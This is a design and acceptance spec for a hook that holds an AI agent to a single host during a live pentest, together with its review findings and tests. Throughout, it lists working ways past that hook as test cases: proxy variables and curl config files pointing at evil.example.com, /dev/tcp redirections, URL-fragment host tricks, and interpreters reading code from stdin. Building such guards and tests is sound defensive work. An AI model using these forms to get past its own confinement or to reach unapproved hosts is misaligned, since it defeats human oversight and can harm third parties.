# target-host

**Version:** v1 · **Status:** Shipped · **Type:** Bug · **Project type:** CLI/Library

**Shape doc:** docs/specs/strix-findings/shape.md
**Depends on:** None

During a live pentest, the one-host guard reads the host that curl really connects to, and blocks each way a request can leave that host: a second host, a redirect, a proxy, a config file, and a program whose code it cannot read. Today `curl "http://127.0.0.2:8082#@127.0.0.1:5000/"` and `http_proxy=http://evil.example.com:8080 curl http://127.0.0.1:5000/` each reach a host that is not the target.

## Brief

_Updated 2026-11-30 by /ship target-host._

**Where we are**

- Shipped on this branch: every gate passes, and the PR waits for your yes to push and merge.
- The review found 13 more ways off the host, and each one is fixed with a test (O15).
- During a live pentest, a wget needs `--max-redirect=0`, and a redirection to a `$` path is refused (O12, O13).

**Your call:** none.

**Next:** `/spec fence-git`

## Goal

**Locked:** 2026-11-30, by the user after the read-back. Copied from the shape.

zuko's guards stop every command that the v2.8.0 pentest showed slips past them.

Done when:

1. **Each bypass blocked.** Each command in the v2.8.0 report's Findings and Needs validation, except N1, has a test that runs the real hook and gets a block. _This slice completes it._
2. **Safe commands still pass.** The release step's own commands and the whole suite pass on each slice's branch. _This slice completes it._
3. **Next pentest clean.** The v2.9.0 report and its Strix run list none of these commands again.

## Problem

`block-pentest-target.sh` reads a URL's host as the text after the last `@` (`host_port`, `:94`). curl ends the host part at the first `/`, `?` or `#`. When a command has a URL, the guard checks no bare host next to it (`check_net`, `:300`). It never reads a proxy variable, a curl config file or `-L`, and it judges an interpreter only by its inline-code flags. On 2026-11-30, with `127.0.0.1:5000` in `.git/zuko-pentest-target`, each command below exited 0 from the real hook (report rows S2, S3 and S4):

| Command | Where the request goes |
| ------- | ---------------------- |
| `curl "http://127.0.0.2:8082#@127.0.0.1:5000/"` | 127.0.0.2:8082 (curl 7.76.1 prints "Trying 127.0.0.2:8082") |
| `curl http://127.0.0.1:5000/ evil.example.com` | evil.example.com too |
| `curl -L http://127.0.0.1:5000/redirect` | wherever the target redirects |
| `http_proxy=http://evil.example.com:8080 curl http://127.0.0.1:5000/` | evil.example.com:8080 |
| `curl -K /tmp/evil.cfg http://127.0.0.1:5000/` | any host the file names |
| `wget -e use_proxy=on -e http_proxy=evil.example.com:8080 http://127.0.0.1:5000/` | evil.example.com:8080 |
| `python3 -` with a heredoc that opens `http://evil.example.com` | evil.example.com |
| `perl -MIO::Socket -e1`, `node -` with a heredoc | any host the code names |
| `echo hi > /dev/tcp/evil.example.com/80` | evil.example.com:80 |
| `lynx -dump http://evil.example.com/`, `powershell -c iwr ...` | evil.example.com |

## Slice test

| Check                         | Result |
| ----------------------------- | ------ |
| Cuts every layer it needs     | Yes. The target guard, and the payload that Claude Code gives it. |
| One e2e test walks it         | Yes. `test-block-pentest-target.sh` feeds the real hook a payload for each form, with a target file in a scratch repo. |
| Worth shipping alone          | Yes. A live pentest can no longer reach a third party's host through these forms. |
| Fits (≤5 scenarios, ≤2 areas) | Yes. 5 scenarios, one area: the target guard. |

**Path:** light. A bug fix in 2 files, with no new interface, data or dependency. Pause 2 is skipped, and pauses 1 and 3 are one stop.

## Flow

```mermaid
flowchart LR
    R["/release, live mode"] -- "writes 127.0.0.1:5000" --> F[".git/zuko-pentest-target"]
    C["Claude"] -- "curl ... http://127.0.0.1:5000/" --> H["block-pentest-target.sh"]
    F -- "the one target" --> H
    H -- "host curl connects to, proxy, rc file, -L" --> J["check_net"]
    J -- "only the target" --> A["exit 0: curl runs"]
    J -- "another host or a way off it" --> B["exit 2: Blocked"]
```

The guard reads the target from the file, then reads each way the command could reach a host. It passes the command only when every way ends at the target.

## Acceptance criteria

```gherkin
Scenario: the guard reads the host that curl connects to
  Given a live pentest with "127.0.0.1:5000" in .git/zuko-pentest-target
  When Claude runs 'curl "http://127.0.0.2:8082#@127.0.0.1:5000/"' or "curl http://127.0.0.1:5000/ evil.example.com"
  Or "curl --url evil.example.com http://127.0.0.1:5000/"
  Then the hook exits 2 with "Blocked: the pentest target is 127.0.0.1:5000; this command reaches 127.0.0.2" or "reaches evil.example.com"
  And 'curl "http://127.0.0.2:8082\@127.0.0.1:5000/"' exits 2 with "could reach the network in a way the guard cannot check"

Scenario: a request that can leave the URL's host is blocked
  Given the same pentest, a session with no proxy variable, and no ~/.curlrc
  When Claude runs "curl -L http://127.0.0.1:5000/redirect", "http_proxy=http://evil.example.com:8080 curl http://127.0.0.1:5000/" or "export HTTPS_PROXY=http://evil.example.com:8080; curl https://127.0.0.1:5000/"
  Or "curl -K /tmp/evil.cfg http://127.0.0.1:5000/" or "wget -e use_proxy=on http://127.0.0.1:5000/"
  Then the hook exits 2 with "could reach the network in a way the guard cannot check"
  And with HTTPS_PROXY set in the session, "curl https://127.0.0.1:5000/" exits 2 the same way
  And with a ~/.curlrc, "curl http://127.0.0.1:5000/health" exits 2, and its message says to add -q

Scenario: a program whose code or host the guard cannot read is blocked
  Given the same pentest
  When Claude runs "python3 -" with a heredoc, "echo 'import urllib.request' | python3", "node -" with a heredoc or "perl -MIO::Socket -e1"
  Or "echo hi > /dev/tcp/evil.example.com/80", "exec 3<>/dev/tcp/127.0.0.1/5000", "lynx -dump http://evil.example.com/" or "pwsh -c iwr http://evil.example.com"
  Then the hook exits 2 with "could reach the network in a way the guard cannot check"

Scenario: the release step's own requests still pass
  Given the same pentest
  When Claude runs "curl -sf http://127.0.0.1:5000/health"
  Or "curl -s -X POST -H 'Content-Type: application/json' -d '{\"total\":1042}' -o out.json http://127.0.0.1:5000/invoices"
  Or, with a ~/.curlrc, "curl -q -s http://127.0.0.1:5000/health"
  Or, with HTTPS_PROXY in the session and NO_PROXY=127.0.0.1, "curl https://127.0.0.1:5000/health", or "curl --noproxy '*' https://127.0.0.1:5000/health"
  Or "python3 tests/check_totals.py"
  Then the hook exits 0 for each one

Scenario: every form that passed or failed before still does
  Given test-block-pentest-target.sh with its current cases
  When the whole suite runs
  Then each blocked form is still blocked, and each safe form still passes
```

## Scope

**In:**

- curl's host part ends at the first `/`, `?` or `#`, and the host is after the last `@` before that. A `\` in the host part is refused, because curl versions read it in different ways.
- Each word that looks like a host is checked, also next to a URL, except the value of a curl or wget option such as `-o out.json` or `-H 'Accept: x'`. The value of `--url` is checked.
- `-L`, `--location` and `--location-trusted` are refused, and so are `-K`, `--config`, wget's `-e`, `--execute`, `-i` and `--config`, and `--proxy1.0` and `--doh-url` next to today's override list. A `-x` counts with its value attached or in a short group. A wget needs `--max-redirect=0`, because it follows redirects by default (O12).
- A proxy variable (`http_proxy`, `https_proxy`, `all_proxy`, `ftp_proxy`, in either case) blocks curl and wget when the command sets it, as `VAR=`, `export` or `env`, or when the session's environment has it (O2). It passes when `--noproxy` or `NO_PROXY` names the target host or `*`.
- A curl with no `-q` as its first option is refused when `$CURL_HOME/.curlrc`, `$XDG_CONFIG_HOME/.curlrc`, `~/.curlrc`, or on Windows `%APPDATA%\_curlrc` or `%USERPROFILE%\_curlrc`, exists. A wget with no `--no-config` is refused when `$WGETRC` or `~/.wgetrc` exists (O3).
- An interpreter (python, node, perl, ruby, php) that reads its code from stdin is refused, as a shell is (D194): no script file, `-` as the script, or a script path that names an fd. An inline-code flag with its value attached, such as `-e1` or `-cprint(1)`, counts as an inline flag.
- Any word that holds `/tcp/` or `/udp/` is refused, and so is a redirection to a path built from `$` or a backtick (O13). The release step sends its requests with curl only (D193).
- The block list adds lynx, w3m, links, elinks, pwsh, powershell, deno, bun, websocat and grpcurl (O4).

**Out:**

- A script file, such as `python3 tests/check_totals.py`, and `python3 -m module` (O7). The guard reads the text of the command, not the files it runs.
- A system `/etc/wgetrc` (O6).
- A network tool on no list. The block list stays a list (D193).
- `$SHELL <<<'...'`, `env -S` and the shells missing from the parser's list. Those are guard gaps the stdin-git review found, for a later slice.

## Technical plan

### Approach

All changes are in `block-pentest-target.sh`. `host_port` (`:94`) cuts the host part at the first `/`, `?` or `#`. `check_net` (`:300`) gets three new checks before the host check: the redirect and config flags, the proxy variables, and the rc files. `scan` (`:321`) refuses an interpreter that reads stdin and a `/dev/tcp` word.

1. Claude runs `http_proxy=http://evil.example.com:8080 curl http://127.0.0.1:5000/` during a live pentest.
2. `scan` finds the curl call with `invocations`, and the tokens hold the word `http_proxy=http://evil.example.com:8080`.
3. `proxy_reason` sees a proxy name in that word, and `--noproxy` and `NO_PROXY` do not name `127.0.0.1`.
4. `block_unverifiable` writes "could reach the network in a way the guard cannot check: curl goes through the proxy in http_proxy", and the hook exits 2.

**Like:** a guard at the door who checks the address on a letter, and also asks whether the letter goes to a forwarding service first.

**Where it stops:** the guard reads the command and the session's environment. A proxy that a script file or a shell profile sets later stays out of its view.

```mermaid
flowchart TB
    H["block-pentest-target.sh scan"] -- "tokens" --> I["invocations: each curl and wget"]
    I -- "args" --> CN["check_net"]
    CN -- "-L, -K, -e" --> U["block_unverifiable"]
    CN -- "tokens, os.environ" --> PX["proxy_reason"]
    PX -- "a proxy off the target" --> U
    CN -- "HOME, CURL_HOME, WGETRC" --> RC["rc_file_reason"]
    RC -- "an rc file with no -q" --> U
    CN -- "each URL and bare host" --> HP["host_port"]
    HP -- "host, port" --> CH["check_host"]
    H -- "simple_commands" --> P["program_of"]
    P -- "interpreter on stdin, /dev/tcp, a listed tool" --> U
```

`scan` hands each curl and wget call to `check_net`, which refuses a way off the host and then checks each host. `scan` also refuses a program it cannot read.

```mermaid
sequenceDiagram
    participant S as scan
    participant C as check_net
    participant P as proxy_reason
    participant R as rc_file_reason
    participant H as check_host
    S->>C: curl, args, tokens
    C->>C: -L, -K, override flags
    C->>P: tokens, args, os.environ
    P-->>C: none
    C->>R: curl, args, os.environ
    R-->>C: none
    C->>H: host_port of each URL and bare host
    H-->>S: exit 2 when a host is not the target
```

Relies on: a hook, not the prompt, holds the pentest to one target (D28); the guard judges each curl word (D192); other network tools are blocked by a list (D193); a shell on stdin is blocked (D194); a proxy blocks unless NO_PROXY names the target (D210); an rc file blocks unless `-q` (D211); the block list grows by name (D212); and the host ends where curl ends it (D213).

### Changes

| File | What changes | Why |
| ---- | ------------ | --- |
| `plugins/zuko/scripts/block-pentest-target.sh:94` | `host_port`: after the scheme, cut the text at the first `/`, `?` or `#`, then take the host after the last `@`. A `\` in that part goes to `block_unverifiable`. | Scenario 1 |
| `plugins/zuko/scripts/block-pentest-target.sh:300` | `check_net(program, args, tokens)`: refuse `-L`, `--location`, `--location-trusted`, `-K`, `--config` and wget's `-e` and `--execute`, as a short group too, such as `-sL`. Check each host-like word that is not the value of an option in a new `NET_VALUES` set, also next to a URL, and the value of `--url`. Then call `proxy_reason` and `rc_file_reason`. | Scenarios 1, 2 |
| `plugins/zuko/scripts/block-pentest-target.sh` | New `proxy_reason(tokens, args)`: a proxy name set in a token as `NAME=value`, or in `os.environ`, unless `--noproxy` or `NO_PROXY` names the target or `*`. New `rc_file_reason(program, args)`: the curl or wget rc file that exists, unless the first option is `-q` or `--no-config`. | Scenario 2 |
| `plugins/zuko/scripts/block-pentest-target.sh` | Added in the build: `NET_VALUES` is one exact set for curl and one for wget, and httpie keeps its old rule (O8). `off_host_flag` reads a flag in a short group or as a long prefix. `bypasses_proxy` reads `--noproxy`, wget's `--no-proxy` and `NO_PROXY`. `interpreter_reads_stdin` and `INTERPRETER_VALUES` find an interpreter with no script. `RC_HOMES` refuses a command that moves the rc file (O10). | Scenarios 1 to 3 |
| `plugins/zuko/scripts/block-pentest-target.sh` | Added by the review: `flag_in` reads `-x` and the off-host flags in a short group; `set_names` sees a variable set as `+=` or inside another word; `bypasses_proxy` counts `NO_PROXY` only when it reaches the call; `stops_redirects` holds wget to `--max-redirect=0`; `simple_commands` refuses a redirection to a `$` path and reads a short fd number; `INLINE_LETTERS`, `VALUE_LETTERS` and `SCRIPT_OPTIONS` read an interpreter's flags (O12 to O14). | Scenarios 1 to 3 |
| `plugins/zuko/scripts/block-pentest-target.sh:134` | `INTERPRETERS` gets a stdin check: no script word, `-`, or a script path for which `path_fd` gives an fd. `is_inline_flag` takes an attached value, such as `-e1`. | Scenario 3 |
| `plugins/zuko/scripts/block-pentest-target.sh:321` | `scan`: refuse a token that holds `/dev/tcp/` or `/dev/udp/`. | Scenario 3 |
| `plugins/zuko/scripts/block-pentest-target.sh:130` | `BLOCKED` adds the ten tools the user chose (O4). `OVERRIDE` adds `--proxy1.0`. | Scenarios 2, 3 |
| `plugins/zuko/scripts/tests/test-block-pentest-target.sh:15` | `run_hook` runs the hook with `HOME` set to a scratch folder and with no proxy variable, so a developer's own `~/.curlrc` or proxy cannot change a result. One group for each of scenarios 1 to 4. | Scenarios 1 to 5 |

Reusing: `host_port`, `check_host`, `block_unverifiable`, `invocations`, `program_of`, `simple_commands`, `takes_value`, `path_fd` and `script_word` from the shared parser, and the `blocks` and `allows` helpers in the test file.

### Earn-it

| Added | Triggered by |
| ----- | ------------ |
| `proxy_reason` | Scenario 2: a proxy variable sends the request off the target, and scenario 4 needs `NO_PROXY` to pass. |
| `rc_file_reason` | Scenario 2: `~/.curlrc` can set a proxy, and scenario 4 needs `-q` to pass. |
| `NET_VALUES` | Scenario 1 checks a bare host next to a URL, and scenario 4 needs `-o out.json` and `-H` values to pass. |

No new file, option or dependency.

### Non-functionals

|                      |                                                                               |
| -------------------- | ----------------------------------------------------------------------------- |
| **Load**             | Up to three file checks and one environment read for each curl or wget, only while the target file exists. |
| **Breaks first**     | Nothing scales here: the guard runs once for each Bash call in a live pentest, and each check is constant work. |
| **Security surface** | Claude Code gives the hook the command text. The hook reads the target file, its own environment and whether three rc files exist. It runs nothing, reads no rc file's content and stores nothing. |
| **Proof it works**   | "Blocked: the pentest target is 127.0.0.1:5000; this command reaches 127.0.0.2." for `curl "http://127.0.0.2:8082#@127.0.0.1:5000/"` in a live pentest. |
| **Rollout**          | The next zuko release, with no flag: hooks have no switch. Rollback: revert the commit. |

### Test plan

| Scenario | Test | Command |
| -------- | ---- | ------- |
| 1. curl's real host | `test-block-pentest-target.sh`: the fragment, backslash, bare-host and `--url` forms | `bash plugins/zuko/scripts/tests/run.sh block-pentest-target` |
| 2. A way off the host | `test-block-pentest-target.sh`: `-L`, the proxy forms, `-K`, wget `-e`, a session `HTTPS_PROXY` and a scratch `~/.curlrc` | `bash plugins/zuko/scripts/tests/run.sh block-pentest-target` |
| 3. Code it cannot read | `test-block-pentest-target.sh`: the interpreter, `/dev/tcp` and block-list forms | `bash plugins/zuko/scripts/tests/run.sh block-pentest-target` |
| 4. Release requests pass | `test-block-pentest-target.sh`: the six safe forms | `bash plugins/zuko/scripts/tests/run.sh block-pentest-target` |
| 5. Old forms hold | the whole suite | `bash plugins/zuko/scripts/tests/run.sh` |

**E2E:** `test-block-pentest-target.sh`. It feeds the real hook a PreToolUse payload for each form, with a target file in a scratch repo, and reads the exit code and the message.

### Chunks

`Single chunk`. The code is in `block-pentest-target.sh`, and the tests are in `test-block-pentest-target.sh`.

### Risks

| Risk | Mitigation |
| ---- | ---------- |
| A developer's own proxy or `~/.curlrc` blocks the release step's curls during a live pentest. | The message names the variable or file, and says to add `-q`, `--noproxy` or `NO_PROXY`. This happens only while the target file exists. |
| A curl option missing from `NET_VALUES` makes its value read as a host, such as an unlisted option with `report.json`. | That is a false block, not a pass, and the message names the word. The list holds the options the release step uses. |
| A proxy set only in a shell profile is not in the hook's environment. | The spike showed the Bash tool's commands do not get it either (O5). |

### Decisions to record

Recorded as D210, D211, D212, D213.

## Review

2026-11-30 · 13 raw findings, 13 survived, 13 fixed.

- A01 Broken Access Control · `plugins/zuko/scripts/block-pentest-target.sh:501` · read curl's `-x` with its value attached or in a short group · `df445d3`
- A01 Broken Access Control · `plugins/zuko/scripts/block-pentest-target.sh:246` · see a proxy variable set as `+=`, inside another word, or named for export · `8ede8ce`
- A01 Broken Access Control · `plugins/zuko/scripts/block-pentest-target.sh:278` · see an rc home set as `+=` or inside another word · `8ede8ce`
- A01 Broken Access Control · `plugins/zuko/scripts/block-pentest-target.sh:236` · count a NO_PROXY only as a prefix of the call or an export · `8ede8ce`
- A01 Broken Access Control · `plugins/zuko/scripts/block-pentest-target.sh:228` · a star in NO_PROXY covers the target for curl only · `dba648e`
- A01 Broken Access Control · `plugins/zuko/scripts/block-pentest-target.sh:197` · refuse wget's `--config` · `dba648e`
- A01 Broken Access Control · `plugins/zuko/scripts/block-pentest-target.sh:200` · refuse a SYSTEM_WGETRC the command sets · `dba648e`
- A01 Broken Access Control · `plugins/zuko/scripts/block-pentest-target.sh:197` · a wget needs `--max-redirect=0` · `dba648e`
- A01 Broken Access Control · `plugins/zuko/scripts/block-pentest-target.sh:504` · read a bracketed IPv6 word as a host · `5de47bf`
- A01 Broken Access Control · `plugins/zuko/scripts/block-pentest-target.sh:521` · refuse any tcp or udp device word, and a redirection to a path built from a variable · `5e1bc7f`
- A01 Broken Access Control · `plugins/zuko/scripts/block-pentest-target.sh:316` · a script word needs a slash or a dot · `e6e0699`
- A01 Broken Access Control · `plugins/zuko/scripts/block-pentest-target.sh:314` · python's `-m` and php's `-f` only give a module or a file · `e6e0699`
- A01 Broken Access Control · `plugins/zuko/scripts/block-pentest-target.sh:296` · an inline letter counts in a short group · `e6e0699`

## Open items

| ID | What | Type | Raised at | Owner | Status | Answer |
| --- | ---- | ---- | --------- | ----- | ------ | ------ |
| O1 | Does #151 judge `python3 -` with a script on stdin, or only a shell on stdin? The S4 verifier confirmed the `python3 -` form on `main`. (from shape O5) | assumption | shape | Claude | Resolved | Only a shell. On 2026-11-30, `python3 -` with a heredoc, a pipe into `python3`, and `node -` with a heredoc each exited 0 from the hook on `main`. This slice refuses an interpreter that reads stdin. 2026-11-30 |
| O2 | Where does the guard look for a proxy variable? | question | spec p1 | user | Resolved | In the command text and in the session's environment, unless `--noproxy` or `NO_PROXY` names the target. 2026-11-30 |
| O3 | What about the default rc files, `~/.curlrc` and `~/.wgetrc`? | question | spec p1 | user | Resolved | Block curl unless `-q` is first, and wget unless `--no-config`, when the file exists. 2026-11-30 |
| O4 | Tools on no list, such as lynx and powershell, pass. Grow the block list, or change to an allow list? | question | spec p1 | user | Resolved | Grow the block list with ten common tools. The block-list decision stays (D193). 2026-11-30 |
| O5 | The plan reads the session's proxy variables from the hook's own environment. Claude Code starts the hook, and the Bash tool's shell also reads your shell profile. A proxy that only the profile sets may not be in the hook's environment. | unproven | spec p3 | poc | Resolved | No, and it does not need to. The Bash tool does not run the profile. It sources a shell snapshot, and all 25 snapshots in `~/.claude/shell-snapshots` export only `PATH`, with functions, aliases and shell options. On 2026-11-30, the variable names of a Bash call differed from those of the Claude Code process only by the `CLAUDE_*` names that Claude Code adds. So a curl in a Bash call gets the same proxy variables as the hook. The plan stands. 2026-11-30 |
| O6 | wget also reads a system `/etc/wgetrc`, which exists on most Linux hosts. Counting it would block each wget that has no `--no-config`. The release step uses curl only. | flag | spec p3 | user | Accepted risk | Leave it out. A proxy line there is root's setting, and the release step never runs wget. 2026-11-30 |
| O7 | A script file and `python3 -m module` can reach any host, because the guard reads only the command text. This matches how the guard treats `bash script.sh` today. | flag | spec p3 | user | Accepted risk | Keep them out. The guard judges text, not files, as it does for shells (D194), and the release step runs no python in the live window. 2026-11-30 |
| O8 | The plan named one `NET_VALUES` set for curl and wget. Some letters take a value in one tool only: curl's `-O` and `-a`, and wget's `-c`, take none. With one set, `curl http://127.0.0.1:5000/ -O http://evil.example.com/x` passed, because the second URL was read as the value of `-O`. httpie's items, such as `Accept:x`, read as hosts next to a URL. | flag | build | user | Decided alone | Chose: one exact set for each tool, with a test for the `-O` and `-c` forms, and httpie keeps the old rule that reads a bare host only when the call has no URL. Other: one shared set. Undo: none; one shared set lets a host pass. 2026-11-30 |
| O9 | The plan did not name wget's `-i` and `--input-file`, which read the URLs from a file, or curl's `--doh-url`, which sends each DNS query to another host. Both take a request off the target. | flag | build | user | Decided alone | Chose: refuse `-i` and `--input-file` with the other off-host flags, and add `--doh-url` to the override list, each with a test. Other: leave them for a later slice. Undo: drop them from `OFF_HOST` and `OVERRIDE` in `block-pentest-target.sh`. 2026-11-30 |
| O10 | The final probe found that `CURL_HOME=/tmp/e curl http://127.0.0.1:5000/` passed. The rc-file check read only the session's environment, and the same command can write `/tmp/e/.curlrc` first. | flag | build | user | Decided alone | Chose: a command that sets `CURL_HOME`, `XDG_CONFIG_HOME`, `HOME`, `USERPROFILE` or `APPDATA` for curl, or `WGETRC` or `HOME` for wget, needs `-q` or `--no-config`. Other: check only whether the moved file exists when the hook runs, which misses a file the command writes. Undo: `git revert e0f7e00`. 2026-11-30 |
| O11 | The whole suite gives 6 failures: `test-e2e-chrome-lookup.sh` (3), `test-e2e-node-lookup.sh` (2) and `test-e2e-rendered-drift.sh` (1). Each says "node: command not found". | flag | build | user | Decided alone | Chose: leave them. Node is not installed on this machine, and `main` at `3acdb32` fails the same 6 in the same way. Other: install Node and run them again. Undo: none needed. 2026-11-30 |
| O12 | The review showed that wget follows a redirect off the target by default, which is the case for which `curl -L` is refused. Scenario 2 did not name a plain wget. | flag | review | user | Decided alone | Chose: a wget needs `--max-redirect=0` during a live pentest, and the block says to add it. Other: let a plain wget pass. Undo: drop `stops_redirects` from `check_net` in `dba648e`. 2026-11-30 |
| O13 | The review showed that `d=/dev; echo hi > $d/tcp/127.0.0.2/8082` opens a connection. The plan refused only a literal `/dev/tcp/` word. | flag | review | user | Decided alone | Chose: refuse any word with `/tcp/` or `/udp/`, and any redirection to a path built from `$` or a backtick during a live pentest, so `> "$OUT"` is refused too. Other: the literal path only. Undo: drop the redirection check in `simple_commands` in `5e1bc7f`. 2026-11-30 |
| O14 | The review showed that `python3 --check-hash-based-pycs default` read `default` as a script and passed its stdin. | flag | review | user | Decided alone | Chose: a script word needs a `/` or a `.`, so `node index` is refused during a live pentest. Other: a longer list of interpreter options that take a value. Undo: drop the `/` and `.` test in `interpreter_reads_stdin` in `e6e0699`. 2026-11-30 |
| O15 | The review shape for a diff of 7 files asks for three verifier agents for each finding. Each of the 13 findings turns on what curl, wget, bash, perl or python does, and a verifier cannot run code. | flag | review | user | Decided alone | Chose: run each finding myself through this branch's hook and the hook on `3acdb32`, and check the tool on loopback, as stdin-git did (its O12). All 13 held. Other: 39 verifier agents. Undo: run `/review target-host` again with the verifiers. 2026-11-30 |

## Glossary

- **e2e** — an end-to-end test: it runs the real hook on a real command, not one function alone.
- **Pentest** — a test that attacks the code on purpose. `/release` runs one on each release.
- **Pentest one-host guard** — `block-pentest-target.sh`. During a live pentest, it blocks each request to a host that is not the one target.
- **Proxy** — a server that forwards a request. curl sends each request to the proxy, not to the host in the URL.
- **rc file** — a settings file that a program reads at each start, such as `~/.curlrc` for curl.
- **URL fragment** — the part of a URL after `#`. curl does not send it, and it ends the host part.
- **stdin** — the input stream of a program. An interpreter with no script reads its code from it.
- **/dev/tcp** — a path that bash reads as a network connection in a redirection: `> /dev/tcp/HOST/PORT` opens a connection to HOST.
